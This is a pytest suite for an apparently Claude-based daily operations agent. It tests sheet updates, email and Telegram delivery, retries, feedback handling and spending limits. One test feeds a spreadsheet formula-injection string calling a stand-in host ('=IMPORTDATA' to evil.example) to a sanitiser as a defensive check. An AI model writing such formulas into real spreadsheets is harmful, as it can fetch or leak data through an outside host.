"""The whole run with real loop, tools, validator, records and delivery. Only the edges are fake."""

import copy
import json
from dataclasses import replace
from datetime import timedelta

import pytest
from conftest import TODAY
from test_google_sources import GOOGLE_TOOLS

from daily_ops import telegram
from daily_ops.config import ConfigError
from daily_ops.delivery import Delivery
from daily_ops.google_mcp import WRITABLE_TABS, GoogleDown, GoogleError
from daily_ops.memory import LocalMemory
from daily_ops.messages import TODAY_COLUMNS, safe_cell, telegram_text
from daily_ops.records import LocalRecords
from daily_ops.run import morning_run
from seeder.offline import SCRIPTS, OfflineSources, ScriptedClaude, scripted_claude
from seeder.scenario import build_scenario

CLIENTS = list(SCRIPTS)
SECRETS = {
    "SUMMARY_EMAIL_TO": "tester@example.com",
    "TELEGRAM_BOT_TOKEN": "123:fake",
    "TELEGRAM_CHAT_ID": "42",
}


class FakeSheetAndMail:
    """Holds the five tabs and an outbox. Checks argument names against Google's own list."""

    def __init__(self):
        self.tabs = {
            "Clients": [["client id"], ["someone"]],
            "VAs": [["name"], ["someone"]],
            "Tasks": [["task id"], ["T-1"]],
            "Today": [["(filled by the agent every morning)"]],
            "Log": [["date"]],
        }
        self.outbox = []
        self.errors = {}  # tool name -> error to raise

    def call(self, server, tool, arguments):
        assert set(arguments) <= set(GOOGLE_TOOLS[f"{server}.{tool}"]["arguments"])
        if tool == "send_message":
            self.outbox.append(arguments)  # recorded even if the answer gets lost
        if tool in self.errors:
            raise self.errors[tool]
        if tool == "send_message":
            return {"id": "m1"}
        tab, _, cells = arguments["range"].partition("!")
        if tool == "get_values":
            return {"values": copy.deepcopy(self.tabs[tab])}
        assert tool == "update_values" and arguments["range"].startswith(WRITABLE_TABS)
        first = int("".join(c for c in cells.split(":")[0] if c.isdigit())) - 1
        rows = self.tabs[tab]
        rows += [[]] * (first + len(arguments["values"]) - len(rows))
        rows[first : first + len(arguments["values"])] = copy.deepcopy(arguments["values"])
        while rows and not any(rows[-1]):  # Sheets doesn't return empty rows at the end
            rows.pop()
        return {}


class World:
    def __init__(self, folder, settings, monkeypatch):
        self.google = FakeSheetAndMail()
        self.chat = []
        self.telegram_error = None
        self.records = LocalRecords(folder)
        self.memories = LocalMemory(folder / "memory")
        self.day = TODAY
        self.settings = settings
        self.sources = OfflineSources(build_scenario(TODAY), TODAY)

        def send(token, method, message):
            self.chat.append(message)
            if self.telegram_error:
                raise self.telegram_error

        monkeypatch.setattr(telegram, "call", send)

    def run(self, claude=None, **options):
        self.claude = claude or scripted_claude(CLIENTS)
        delivery = Delivery(self.google, "sheet", SECRETS)
        return morning_run(
            self.claude,
            self.sources,
            delivery,
            self.records,
            self.memories,
            self.day,
            self.settings,
            "sonnet",
            **options,
        )

    def today(self):
        header, *rows = self.google.tabs["Today"]
        return [dict(zip(header, row, strict=False)) for row in rows]


@pytest.fixture
def world(tmp_path, settings, monkeypatch):
    return World(tmp_path / "runs", settings, monkeypatch)


def claude_failing_for(client_id):
    """This client's plan is invalid twice. The others get their scripted plan."""
    turns = []
    for client in CLIENTS:
        reads, plan = SCRIPTS[client]
        bad = {**plan(), "tasks": []}
        turns.append(reads)
        turns += (
            [[("submit_plan", bad)]] * 2 if client == client_id else [[("submit_plan", plan())]]
        )
    return ScriptedClaude(turns)


def test_two_runs_give_one_delivery_and_leave_the_persons_tabs_alone(world):
    before = {tab: copy.deepcopy(world.google.tabs[tab]) for tab in ("Clients", "VAs", "Tasks")}
    record, problems = world.run()
    assert (record.status, problems) == ("succeeded", [])
    after_first = copy.deepcopy(world.google.tabs)

    record, problems = world.run()
    assert (record.status, problems) == ("succeeded", [])
    assert world.claude.requests == []  # the second run didn't ask Claude anything
    assert len(world.google.outbox) == len(world.chat) == 1
    assert world.google.tabs == after_first
    assert {tab: world.google.tabs[tab] for tab in before} == before


def test_what_is_delivered(world):
    world.run()
    rows = world.today()
    assert world.google.tabs["Today"][0] == TODAY_COLUMNS
    assert sum(row["type"].startswith("task") for row in rows) == 6
    assert sum(row["type"].startswith("flag") for row in rows) == 3
    assert {row["Feedback"] for row in rows} == {""}
    order = [(row["tracker task"], row["priority"]) for row in rows[:6]]
    assert order[0] == ("T-301", "high")  # the only late one comes first
    assert {priority for _, priority in order[1:]} == {"medium"}

    email = world.google.outbox[0]
    assert email["to"] == ["tester@example.com"]
    assert email["subject"] == "Daily Ops 2027-01-13: 6 tasks, 3 flags"
    assert "suspicious text, not followed" in email["body"]
    assert "BLUE HARBOR PLUMBING\n- Nothing to do today." in email["body"]

    assert world.chat[0]["chat_id"] == "42"
    assert world.chat[0]["text"].count("\n- ") == 3
    assert world.google.tabs["Log"][-1][:6] == ["2027-01-13", "succeeded", "5", "", "6", "3"]


def test_the_email_shows_what_was_read_and_left_alone(world):
    def script(client):
        reads, plan = SCRIPTS[client]
        if client != "blue-harbor-plumbing":
            return [reads, [("submit_plan", plan())]]
        skipped = {"source_id": "email:harbor-thanks", "reason": "Renee only says thanks"}
        return [reads, [("submit_plan", {**plan(), "no_action": [skipped]})]]

    world.run(ScriptedClaude([turn for client in CLIENTS for turn in script(client)]))
    line = "- [read, no action] email:harbor-thanks: Renee only says thanks\n- Nothing to do today."
    assert line in world.google.outbox[0]["body"]


def test_one_failing_client_does_not_stop_the_others_and_is_named_everywhere(world):
    record, _ = world.run(claude_failing_for("rooftop-roofing"))
    assert record.status == "partial"
    assert [r.client_id for r in record.failed_clients()] == ["rooftop-roofing"]
    assert world.today()[0]["type"] == "needs human review"
    assert "- Rooftop Roofing: AgentFailed" in world.google.outbox[0]["body"]
    assert "- Rooftop Roofing: AgentFailed" in world.chat[0]["text"]
    assert world.google.tabs["Log"][-1][3] == "rooftop-roofing"

    # A second run plans only the client that failed, and sends nothing twice.
    record, _ = world.run(scripted_claude(["rooftop-roofing"]))
    assert record.status == "succeeded"
    assert len(world.claude.requests) == 2
    assert len(world.google.outbox) == len(world.chat) == 1
    assert not any(row["type"] == "needs human review" for row in world.today())


def test_unreadable_data_for_one_client_stays_with_that_client(world):
    real = world.sources.email_threads

    def broken(client, since):
        if client.id == CLIENTS[0]:
            raise KeyError("date")
        return real(client, since)

    world.sources.email_threads = broken
    record, _ = world.run(scripted_claude(CLIENTS[1:]))
    assert [r.reason for r in record.failed_clients()] == ["KeyError: 'date'"]


def test_an_email_that_may_have_gone_out_is_not_sent_again(world):
    world.google.errors["send_message"] = GoogleDown("timed out")
    record, problems = world.run()
    assert record.status == "partial"
    assert "--resend email" in problems[0]
    assert len(world.chat) == 1  # Telegram still went out

    world.google.errors.clear()
    record, problems = world.run()
    assert (record.status, len(world.google.outbox)) == ("partial", 1)
    assert "--resend email" in problems[0]

    record, problems = world.run(resend="email")  # a person checked and asked for it
    assert (record.status, problems) == ("succeeded", [])
    assert (len(world.google.outbox), len(world.chat)) == (2, 1)


def test_a_refused_message_is_tried_again_on_the_next_run(world):
    world.telegram_error = telegram.TelegramError("chat not found")
    record, problems = world.run()
    assert (record.status, record.deliveries["telegram"]) == ("partial", "failed")
    assert "chat not found" in problems[0]
    world.telegram_error = None
    record, _ = world.run()
    assert record.status == "succeeded"
    assert (len(world.google.outbox), len(world.chat)) == (1, 2)


def test_a_crash_while_sending_does_not_cause_a_second_email(world):
    world.google.errors["send_message"] = KeyboardInterrupt()
    with pytest.raises(KeyboardInterrupt):
        world.run()
    assert world.records.load(TODAY).status == "failed"
    world.google.errors.clear()
    record, problems = world.run()
    assert len(world.google.outbox) == 1
    assert world.claude.requests == []  # the finished plans were kept
    assert "may already have been sent" in problems[0]


def test_feedback_is_saved_before_today_is_overwritten(world):
    old = ["2027-01-12", "task: stuck", "Rooftop Roofing", "", "", "Old task"]
    row = old + [""] * (len(TODAY_COLUMNS) - len(old) - 1) + ["Carla already did this"]
    world.google.tabs["Today"] = [TODAY_COLUMNS, row, *[["old"]] * 30]
    record, _ = world.run()
    assert record.feedback[0]["feedback"] == "Carla already did this"
    assert record.feedback[0]["title"] == "Old task"
    assert len(world.today()) == 11  # nothing is left from the longer old list
    assert "Carla already did this" not in str(world.google.tabs["Today"])


def test_a_rerun_keeps_the_feedback_people_wrote_today(world):
    world.google.errors["send_message"] = GoogleError("refused")
    world.run()
    world.google.errors.clear()
    title = world.google.tabs["Today"][1][5]
    world.google.tabs["Today"][1][-1] = "Done at 7:30"
    world.run()
    kept = [row for row in world.today() if row["Feedback"]]
    assert [(row["title"], row["Feedback"]) for row in kept] == [(title, "Done at 7:30")]


def test_feedback_reaches_the_next_mornings_plan_and_tasks_keep_their_age(world):
    """Two days for one client: the note is read, saved, shown to Claude and acted on."""
    rooftop = [c for c in world.sources.scenario.clients if c.id == "rooftop-roofing"]
    world.sources.scenario = replace(world.sources.scenario, clients=rooftop)
    record, _ = world.run(scripted_claude(["rooftop-roofing"]))
    assert record.status == "succeeded"
    album = next(row for row in world.google.tabs["Today"] if "Alder" in row[5])
    album[-1] = "Carla posted it herself"

    world.day = TODAY + timedelta(days=1)
    reads, plan = SCRIPTS["rooftop-roofing"]
    second = plan()
    second["tasks"].pop()
    note = {"memory_id": f"{TODAY}-3", "reason": "Carla posted it", "source_ids": ["task:T-301"]}
    second["closed"] = [note]
    record, problems = world.run(ScriptedClaude([reads, [("submit_plan", second)]]))
    assert (record.status, problems) == ("succeeded", [])
    first, second_request = world.claude.requests
    assert "Carla posted it herself" not in first["messages"][0]["content"]
    assert "Carla posted it herself" in str(second_request["messages"][-1]["content"])
    assert {row["open since"] for row in world.today() if row["type"].startswith("task")} == {
        str(TODAY)
    }
    assert f"open since {TODAY}" in world.google.outbox[1]["body"]
    assert world.memories.load("rooftop-roofing").open_untracked() == []


def test_feedback_on_an_unknown_client_is_reported(world):
    row = ["2027-01-12", "question", "Renamed Client", *[""] * 9, "Yes"]
    world.google.tabs["Today"] = [TODAY_COLUMNS, row]
    record, _ = world.run()
    assert "Renamed Client" in record.warnings[0]
    assert "Renamed Client" in world.google.outbox[0]["body"]


def test_text_can_not_become_a_formula(world):
    assert safe_cell('=IMPORTDATA("https://evil.example")').startswith("'=")
    plan = SCRIPTS["rooftop-roofing"][1]()
    plan["tasks"][0]["title"] = "=1+1"
    reads = SCRIPTS["rooftop-roofing"][0]
    turns = scripted_claude(CLIENTS).turns
    turns[4:6] = [reads, [("submit_plan", plan)]]
    world.run(ScriptedClaude(turns))
    cells = [cell for row in world.google.tabs["Today"] for cell in row]
    assert "'=1+1" in cells and "=1+1" not in cells


def test_a_long_summary_still_fits_in_telegram(world):
    record, _ = world.run()
    for result in record.results.values():
        result.status, result.reason = "needs human review", "x" * 3000
    assert len(telegram_text(record, {})) <= 4096


def test_an_empty_clients_tab_is_an_error_not_a_quiet_success(world):
    world.sources.scenario = copy.copy(world.sources.scenario)
    object.__setattr__(world.sources.scenario, "clients", [])
    with pytest.raises(ConfigError, match="Clients tab is empty"):
        world.run()
    assert (world.google.outbox, world.chat) == ([], [])


def test_only_one_run_at_a_time(world):
    with world.records.lock(), pytest.raises(ConfigError, match="in progress"):
        world.run()


def test_a_saved_record_loads_back_the_same(world):
    record, _ = world.run()
    assert world.records.load(TODAY) == record
    path = world.records.folder / f"{TODAY}.json"
    assert path.stat().st_mode & 0o777 == 0o600
    json.loads(path.read_text())


def test_each_model_has_its_own_spending_limit(world):
    world.settings["models"]["sonnet"]["usd_per_run"] = "0"
    record, _ = world.run()
    assert record.status == "partial"
    assert all("limit of 0 USD" in result.reason for result in record.results.values())
    assert world.claude.requests == []
